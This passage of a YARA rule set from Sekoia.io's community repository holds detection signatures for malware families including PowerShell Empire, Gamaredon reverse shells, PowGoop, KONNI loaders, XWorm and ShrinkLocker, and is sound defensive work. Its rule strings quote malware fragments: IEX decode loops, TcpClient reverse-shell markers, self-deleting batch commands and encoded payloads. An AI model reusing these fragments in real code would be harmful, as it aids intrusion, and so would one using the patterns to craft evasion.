		$ = "UnzipAFile"
		$ = "check.bat"
		$ = "FOF_SILENT"
		$ = "fLieObj"

	condition:
		filesize < 1MB and 3 of them
}

rule SEKOIA_Apt_Cloudatlas_Powershower_Obfuscated : FILE
{
	meta:
		description = "Detects obfuscated version of PowerShower"
		author = "Sekoia.io"
		id = "f76ab9d8-7753-4a17-aedd-fc9c3b8cd322"
		date = "2022-11-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_cloudatlas_powershower_obfuscated.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "fdb1edb3982eb5356cdf5fd1fa9fcc41d5048848b2a05589e87836ac0b05ec7a"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "{0}{1}{2}{3}{4}{5}{6}{7}{8}" ascii wide
		$s2 = "{000}{001}{002}{003}{004}{005}{006}{007}{008}" ascii wide
		$s3 = "::Unicode.GetString([System.Convert]::FromBase64String(" ascii wide

	condition:
		($s1 in ( 0 .. 100 ) or $s2 in ( 0 .. 100 ) ) and $s3 in ( filesize -200 .. filesize )
}

rule SEKOIA_Apt_Kimsuky_Sharpext_Compromised_Securepreferences
{
	meta:
		description = "Detects compromised Chrome SecurePreferences file"
		author = "Sekoia.io"
		id = "aeda5d15-82e1-4ffc-8252-1eb4fc78d024"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharpext_compromised_securepreferences.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "662358fdb4c4cfa9984d06e391ade52e1c7a3d7b78724aea4fb0d6035fe2e7b2"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "\"devtools\", \"tabs\", \"webNavigation\", \"webRequest\", \"webRequestBlocking\""
		$ = "AppData\\\\Roaming"
		$ = "https://*/*"

	condition:
		all of them
}

rule SEKOIA_Spyware_And_Strongpity_Mobile_Backdoor : FILE
{
	meta:
		description = "Detect the mobile backdoor using the name used in the certificate"
		author = "Sekoia.io"
		id = "58ceb85b-d94f-47b2-86e4-59bd41f4fea8"
		date = "2023-01-16"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/spyware_and_strongpity_mobile_backdoor.yar#L1-L15"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "9005fe938433223f32642f6bbf7c4c58f0b927a006e283c8b12f79103ec02cfc"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "Elizabeth Mckinsen0"

	condition:
		all of them and filesize > 2MB
}

rule SEKOIA_Backdoor_Powershellempire_Gen : FILE
{
	meta:
		description = "Detects EmpirePowershell"
		author = "Sekoia.io"
		id = "36050a5b-bdca-45cd-8e26-7129fdcbf1e8"
		date = "2022-04-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/backdoor_powershellempire_gen.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "21f255bcfb6da2aa996ed61ff5fb29a9355de6169095f7c3141a1b7f3cea5c2d"
		score = 75
		quality = 76
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "%{$J=($J+$S[$_]+$K[$_%$K.COUNt])%256;" nocase wide ascii
		$ = "($IV+$K))|IEX" nocase wide ascii

	condition:
		all of them and filesize < 1MB
}

rule SEKOIA_Apt_Oilrig_Powerexchange : FILE
{
	meta:
		description = "Detects OilRig's PowerExchange backdoor"
		author = "Sekoia.io"
		id = "cb6b370f-7b05-480b-865e-ac81ded4a2a4"
		date = "2023-10-24"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_oilrig_powerexchange.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "5e505e9bbb17500f7e9a316b66bccb62089172582478230e0bda736bbefa1fd6"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "($h.value).PadRight((($h.value).Length+($h.value).Length%4),'='" ascii wide
		$ = "(($h.value).Length%4 -ne 0)" ascii wide
		$ = "-match \"@@(.*)@@\"" ascii wide
		$ = "[Environment]::NewLine+$_.Exception.Message | Out-File -FilePath" ascii wide
		$ = "ContainsSubjectStrings.Add(\"@@\")" ascii wide

	condition:
		2 of them and filesize < 50KB
}

rule SEKOIA_Apt_Gamaredon_Powerrevshell : FILE
{
	meta:
		description = "Detects Powershell reverse shell"
		author = "Sekoia.io"
		id = "b5161c23-c607-4096-9f4a-1be516a0a614"
		date = "2023-02-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_gamaredon_powerrevshell.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "fc5abcdf47641c1e7978cf076550f38987305bb2171b3e65f7865102a065af43"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "iex $enc.GetString("
		$ = "$stream.Write"
		$ = ".).FullName"
		$ = "Sockets.TcpClient"
		$ = "\">\";"

	condition:
		all of them and filesize < 3000
}

rule SEKOIA_Apt_Muddywater_Powgoop_Decode_Loop : FILE
{
	meta:
		description = "Detects the loop used in PowGoop and its loader"
		author = "Sekoia.io"
		id = "644ed1c4-e0e1-496e-9efc-7d9e15565f7b"
		date = "2022-01-13"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_muddywater_powgoop_decode_loop.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "1d60f53014fb1934a85a573856244431c8f565c2f024511991817e6235566815"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "System.Collections.Generic.List[System.Object]" ascii wide
		$s2 = "$d.Add($in[$i]);" ascii wide
		$s3 = "[System.Convert]::FromBase64String(" ascii wide

	condition:
		filesize < 1MB and $s2 in ( @s1 .. @s1 + 400 ) and $s3 in ( @s1 .. @s1 + 400 )
}

rule SEKOIA_Loader_Win_Konni_Bat : FILE
{
	meta:
		description = "Detect the BAT files (named trap.bat or yup.bat) used by KONNI"
		author = "Sekoia.io"
		id = "e8921336-6c91-4b46-bd3f-3cf4a9b31082"
		date = "2023-09-26"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_win_konni_bat.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "3476e41461692c3ccfc0ef47a4d5b8822c4940987755763d2a5913e27d9350d4"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "del /f /q \"%~dp0\\*.zip\" > nul"
		$ = "del /f /q \"%~dp0\\*.xml\" > nul"
		$ = "del /f /q \"%~dp0\\wpnprv*.dll\" > nul"
		$ = "del /f /q \"%~dp0\\*.bat\" > nul"
		$ = "del /f /q \"%~dpnx0\" > nul"
		$ = "echo %~dp0 | findstr /i \"system32\" > nul"
		$ = "if %ERRORLEVEL% equ 0 (goto INSTALL) else (goto COPYFILE)"
		$ = "if exist \"%ProgramFiles(x86)%\" ("

	condition:
		3 of them and filesize < 3KB
}

rule SEKOIA_Apt_Kimsuky_Sharptongue_C2_Source
{
	meta:
		description = "Detects the PHP code of the SharpTongue C2"
		author = "Sekoia.io"
		id = "a2ccf773-511c-4088-8bcf-b923291d024b"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharptongue_c2_source.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "c301a99876cfe2863546c990654aa922f9327e0eb010968eaea43f1d8ced76da"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "<?php"
		$ = "foreach($_GET as $variable => $value)"
		$ = "$chk=$value"
		$ = "base64_encode($ip)"

	condition:
		all of them
}

rule SEKOIA_Xworm_Dotnet_Injector
{
	meta:
		description = ".NET injector used by XWorm TA"
		author = "Sekoia.io"
		id = "50581a9d-afc3-43da-9e34-3a553cbd01b4"
		date = "2022-12-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/xworm_dotnet_injector.yar#L1-L21"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "4777edacf4719e602ae1fb7204ea97cd594277faa1c2b7ad430066ad82b40768"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$first_payload = "jBGIcSr2fKhj1ZT2YNLBTcYYeAw/vWUT98dCA/H6hpI+dY+lkoSe1ATx7XEIXKtAdTSwl1PKhNROoxstXsnsHTZbS2ikRLv6lmHd5v09DltsPeXIOA789wZC8qR1OScJFohGxuWQSQ8K2TAFUQAntIFdX+Om1QZUARdDnb4f+P8VFucU9avWD75yK1IcTDDDEYwvm/rwUYTqWitcrfIY+aFcgQwyvEzkN7Pbsah4Kts+XmK0C3TzlnDd2mz6TdsPphGbBxcbBdZGMTyzunZUEKRYea7xM6u+az9v7m6a1G6vhsSqz4C/nleDmzL2dIVnVR6Ni6+0hlExcP" wide
		$rijndael_key1 = { e5 a0 b1 e8 89 be e8 8e 8e e4 bb a3 e5 ba b5 e9 85 8d e7 89 b9 e6 b0 8f e5 85 8b e9 9b 99 e8 89 be e5 8b 92 e6 8b 89 e6 a1 83 e9 ad 9a e6 88 91 e6 96 af e6 a1 83 e5 ba 95 e5 be b7 }
		$rijndael_key2 = { e7 9b 9f e7 91 aa e6 a1 83 e9 87 91 e5 90 89 e9 97 95 e5 a0 b1 e9 9b 99 e9 97 95 e5 96 ac e5 ba 95 e5 a0 b1 e5 be b7 e6 8b 89 e5 92 8c e7 a0 b4 e7 88 be e9 a6 ac e6 88 91 e5 8a a0 }
		$rijndael_key3 = { e6 9b b2 e6 b0 8f e5 ba b5 e5 a3 ab e9 97 95 e5 be b7 e6 96 af e8 9b 8b }
		$s1 = "fullofdick"
		$s2 = "holdmeback"
		$s3 = "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\RegAsm.exe" wide

	condition:
		($first_payload and all of ( $rijndael_key* ) ) or 2 of ( $s* )
}

rule SEKOIA_Apt_Gamaredon_Subtle_Paws : FILE
{
	meta:
		description = "SUBTLE-PAWS powershell backdoor used by Gamaredon"
		author = "Sekoia.io"
		id = "1950f886-97d2-4aa1-8f13-2947eba706e4"
		date = "2024-02-09"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_gamaredon_subtle_paws.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "2fcebcf3401912e06ca4a34bf4e8d5318c6b2e08b00c4939ab932f3fb94cbc89"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "$splitter" ascii wide
		$s2 = "[System.Convert]::FromBase64String" ascii wide
		$s3 = "$_;$var2 =\"var1\";$var3" ascii wide
		$s4 = "foreach-object{$_|powershell -noprofile -}" ascii wide

	condition:
		$s1 and $s2 and ( $s3 or $s4 ) and filesize < 100KB
}

rule SEKOIA_Generic_Sharpshooter_Payload_11 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "703d2eb2-c9fd-4891-ba95-f94a8313618e"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_11.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "00c0dcc244db608d3a0d7500cdebadcc69ba0d56091a0a1fd7d58c27d255861f"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "decodeHex = EL.NodeTypedValue"
		$ = "Private Function decodeHex(hex)"
		$ = "serialized_obj = serialized_obj & "
		$ = "d.DynamicInvoke(al.ToArray()).CreateInstance(entry_class)"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Ransomware_Win_Shrinklocker
{
	meta:
		description = "Detects files related to the ShrinkLocker ransomware"
		author = "Sekoia.io"
		id = "93a6fbdd-ad62-456a-a1a5-b5ae3b242004"
		date = "2024-06-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/ransomware_win_shrinklocker.yar#L1-L25"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "7770b0946b9bb482f23c4ce0d753393e0d42a6fd8b31029847d74356296f0cf1"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$a = "shrinkdisk" ascii fullword
		$b = "BitLocker" ascii fullword
		$c = "diskpart" ascii fullword
		$d = "disk.vbs" ascii fullword
		$e = "strDriveLetter" ascii fullword
		$f = "shrinkcomplate" ascii fullword
		$g = "ADODB.Stream" ascii fullword
		$h = "Win32_OperatingSystem" ascii fullword
		$i = "HKLM\\System\\CurrentControlSet\\Control\\Terminal Server" ascii fullword
		$j = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" ascii fullword
		$k = "HKLM\\SOFTWARE\\Policies\\Microsoft\\FVE" ascii fullword

	condition:
		9 of them
}

rule SEKOIA_Apt_Kimsuky_Sharptongue_Vbslauncher_Strings : FILE
{
	meta:
		description = "Detects VBS Launchers used by SharpTongue"
		author = "Sekoia.io"
		id = "82bd648c-2961-4945-950e-8fb1e4650338"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharptongue_vbslauncher_strings.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "9e1383a71b4ab5ca1de5016061f0e9c83e6f3e1a41eef25dae15cd1aab8b581f"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "powershell" ascii wide
		$ = "On Error Resume Next" ascii wide
		$ = "oShell.run(tmp0,0" ascii wide

	condition:
		all of them and filesize < 10KB
}

rule SEKOIA_Clipper_Win_Atlas_Strings
{
	meta:
		description = "Detects Atlas Clipper"
		author = "Sekoia.io"
		id = "f08c6af6-c325-4f7d-8686-575b25550d6a"
		date = "2023-07-10"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/clipper_win_atlas_strings.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "c8ad062b69dfe996a488ee9c79f0e7e0016f57f5b54fc39aeb4e207d2a42aa75"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "C:/Users/box/Desktop/ATLAS/ATLAS/main.go" ascii
		$s2 = "ATLAS Clipper" ascii
		$s3 = "Victim: %s" ascii
		$s4 = "Attacker: %s" ascii
		$s5 = "Install Path: %s" ascii
		$s6 = "HWID: %s" ascii
		$s7 = "Install Date: %s" ascii
		$s8 = "https://t.me/atlasclipper_channel" ascii

	condition:
		all of them
}

rule SEKOIA_Evilnumpayload_Fmtstr
{
	meta:
		description = "Detect payload of EvilNum"
		author = "Sekoia.io"
		id = "980c58e4-e04d-4076-a92e-2c04ced19ece"
		date = "2022-07-25"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/evilnumpayload_fmtstr.yar#L1-L28"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "7aa55d0677e58658bb76a2d7386a7434011b5f9b8c9de1b718c37f85907ddcc3"
		score = 75
		quality = 80
		tags = ""
		version = "1.1"
		classification = "TLP:CLEAR"

	strings:
		$fmtstr01 = "{\"v\":\"" ascii wide
		$fmtstr02 = ",\"u\":\"" ascii wide
		$fmtstr03 = ",\"a\":\"" ascii wide
		$fmtstr04 = ",\"w\":\"" ascii wide
		$fmtstr05 = ",\"d\":\"" ascii wide
		$fmtstr06 = ",\"n\":\"" ascii wide
		$fmtstr07 = ",\"r\":\"1\"" ascii wide
		$fmtstr08 = ",\"r\":\"0\"" ascii wide
		$fmtstr09 = ",\"xn\":\"" ascii wide
		$fmtstr10 = ",\"s\":0}" ascii wide
		$fmtstr11 = "{\"u\":\"" ascii wide
		$fmtstr12 = "\",\"sc\":1" ascii wide
		$fmtstr13 = ",\"dt\":\"" ascii wide

	condition:
		8 of ( $fmtstr* )
}

rule SEKOIA_Tool_Powershell_Unicorn : FILE
{
	meta:
		description = "Detects Unicorn Powershell"
		author = "Sekoia.io"
		id = "287c1669-2ee1-488e-bf66-a99bfe309c90"
		date = "2022-08-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_powershell_unicorn.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "8be79789cf77d4f304d9fef4ad6a2d2ac7686b015fff3301fb3e369f2f06230a"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = ").value.toString() ('JAB" ascii wide
		$ = ").value.toString());powershell (" ascii wide
		$ = "powershell /w 1 " ascii wide

	condition:
		all of them and filesize < 100KB
}

rule SEKOIA_Apt_Tortoiseshell_Wateringhole_Script : FILE
{
	meta:
		description = "Detect's Tortoiseshell WH script"
		author = "Sekoia.io"
		id = "58c5ae66-fe09-497c-80bf-20feee4d95e7"
		date = "2023-05-24"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_tortoiseshell_wateringhole_script.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "8ad886443b1bd17048054b57650d38cda1ffccc10fedfac86283a41daf956dc2"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "btoa(pluggin.toString())"
		$ = "btoa(document.referrer)"
		$ = "pluggin.push(navigator.plugins[i]"
		$ = "navigator.language"
		$ = "window.RTCPeerConnection"
		$ = "sha256(canvas.toDataURL("
		$ = "canvas.getContext('2d"
		$ = "noop = function() {},"

	condition:
		5 of them and filesize < 10000
}

rule SEKOIA_Implant_Win_Quasarrat
{
	meta:
		description = "Detect QuasarRAT (reted from samples 2023-03)"
		author = "Sekoia.io"
		id = "492fdffc-8e5f-4225-a2eb-cd6d80e6bcb8"
		date = "2023-03-17"
		modified = "2024-12-19"
		reference = "https://blog.alyac.co.kr/5103"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/implant_win_quasarrat.yar#L1-L25"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d3c1d65a23aaea5423025cb2f755d0f2298cbf02b2a4e34430eae8c3e1263185"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = {63 00 68 00 63 00 70 00 20 00 36 00 35 00 30 00 30 00 31 00}
		$ = {65 00 63 00 68 00 6f 00 20 00 44 00 4f 00 4e 00 54 00 20 00 43 00 4c 00 4f 00 53 00 45 00 20 00 54 00 48 00 49 00 53 00 20 00 57 00 49 00 4e 00 44 00 4f 00 57 00 21 00}
		$ = {70 00 69 00 6e 00 67 00 20 00 2d 00 6e 00 20 00 31 00 30 00 20 00 6c 00 6f 00 63 00 61 00 6c 00 68 00 6f 00 73 00 74 00 20 00 3e 00 20 00 6e 00 75 00 6c 00}
		$ = {64 00 65 00 6c 00 20 00 2f 00 61 00 20 00 2f 00 71 00 20 00 2f 00 66 00 20 00 22 00}
		$ = "DoShellExecute"
		$ = "DoDownloadFile"

	condition:
		all of them
}

rule SEKOIA_Apt_Muddywater_Powgoop_Decoded : FILE
{
	meta:
		description = "Detects decoded PowGoop malware"
		author = "Sekoia.io"
		id = "194cb9ef-da96-42b6-a3b5-b0aee7495f2c"
		date = "2022-01-13"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_muddywater_powgoop_decoded.yar#L1-L26"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "6654d8107bb2ad6344f1fa03c6525ed9a0b8e49627787355efe857e80a02eca4"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$h1 = "[System.Net.WebRequest]::Create(" ascii wide
		$h2 = "Headers.Add('Authorization'" ascii wide
		$h3 = "Headers.Add('Cookie',('value=' + $ec + ';')" ascii wide
		$h4 = ".GetResponse()" ascii wide
		$h5 = "GetResponseStream()" ascii wide
		$c1 = "return (65..90) + (97..122) | Get-Random -Count" ascii wide
		$c2 = "% {[char]$_}" ascii wide

	condition:
		filesize > 1KB and filesize < 1MB and ( $h2 in ( @h1 .. @h5 ) and $h3 in ( @h1 .. @h5 ) and $h4 in ( @h1 .. @h5 ) ) or ( $c2 in ( @c1 .. @c1 + 50 ) ) and true
}

rule SEKOIA_Crime_Sload_Powershellarchiveexfiltrator_Strings : FILE
{
	meta:
		description = "No description has been set in the source file - SEKOIA"
		author = "Sekoia.io"
		id = "3934696a-2116-49cb-9f75-3740767ad6f3"
		date = "2022-08-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/crime_sload_powershellarchiveexfiltrator_strings.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "7d6234ced7e5915a5b27ce2065772c74adb5c2398a8c972421fb5ec6b1b7771f"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "if ($wr1 -or $wr2){"
		$ = "if ($zp1 -or $zp2){"
		$ = "-join ((65..90) + (97..122) | Get-Random -Count 16 | % {[char]$_});"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Win_Clipper_Generic : FILE
{
	meta:
		description = "Clipper found during investigation: 892a9edb03db3fd88fecc1e1a2f56a7339f16f6734e8d77e6538ea2c8c9026d6"
		author = "Sekoia.io"
		id = "a94b3d01-dbc7-41e4-8d45-793bf443b1d2"
		date = "2024-07-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/win_clipper_generic.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "f2fb2285adb10269aaf3d028d3803775ad86833b36cf24dabb8d404a6380b505"
		score = 75
		quality = 78
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s = { 24 72 61 6e 70 74 68 20 3d 20 69 66 20 28 28 47 65 74 2d 52 61 6e 64 6f 6d 29 20 25 20 32 29 20 7b 20 4a 6f 69 6e 2d 50 61 74 68 20 24 65 6e 76 3a 54 45 4d 50 20 22 24 72 61 6e 2e 70 73 31 22 20 7d 20 65 6c 73 65 20 7b 20 4a 6f 69 6e 2d 50 61 74 68 20 24 65 6e 76 3a 41 50 50 44 41 54 41 20 22 24 72 61 6e 2e 70 73 31 22 20 7d  }

	condition:
		filesize > 1KB and all of them
}

rule SEKOIA_Latrodectus_Br4_Js_Dropper
{
	meta:
		description = "Detect the JS script used to drop Latrodectus"
		author = "Sekoia.io"
		id = "042a598d-66fa-4994-a793-228355abd5dd"
		date = "2024-06-25"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/latrodectus_br4_js_dropper.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a835bd9a9ad68fd2f285ec5c04a5c78ba5ca85381ff30048ac375bef220fd72f"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = " installer.InstallProduct(msiPath);" ascii
		$s2 = "new ActiveXObject(\"WindowsInstaller.Installer\");" ascii

	condition:
		all of them
}

rule SEKOIA_Generic_Sharpshooter_Payload_10 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "477f8b92-e231-460c-8660-487d0a97f0e2"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_10.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "6ded3f5b7e9c7f2c09e3bc0869e41775e4bb31a39e6fef8209f50f5091e8d2e2"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "length = enc.GetByteCount_2(b);"
		$ = "ms.Write(ba, 0, (length / 4) * 3);"
		$ = "d.DynamicInvoke(al.ToArray()).CreateInstance(entry_class);"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Apt_Reaper_2Fa_Phishing_Webpage
{
	meta:
		description = "Detects Reaper 2FA phishing webpage"
		author = "Sekoia.io"
		id = "348ca2ad-c8f9-4aed-8a27-95caa3a34f4b"
		date = "2023-03-09"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_reaper_2fa_phishing_webpage.yar#L1-L23"
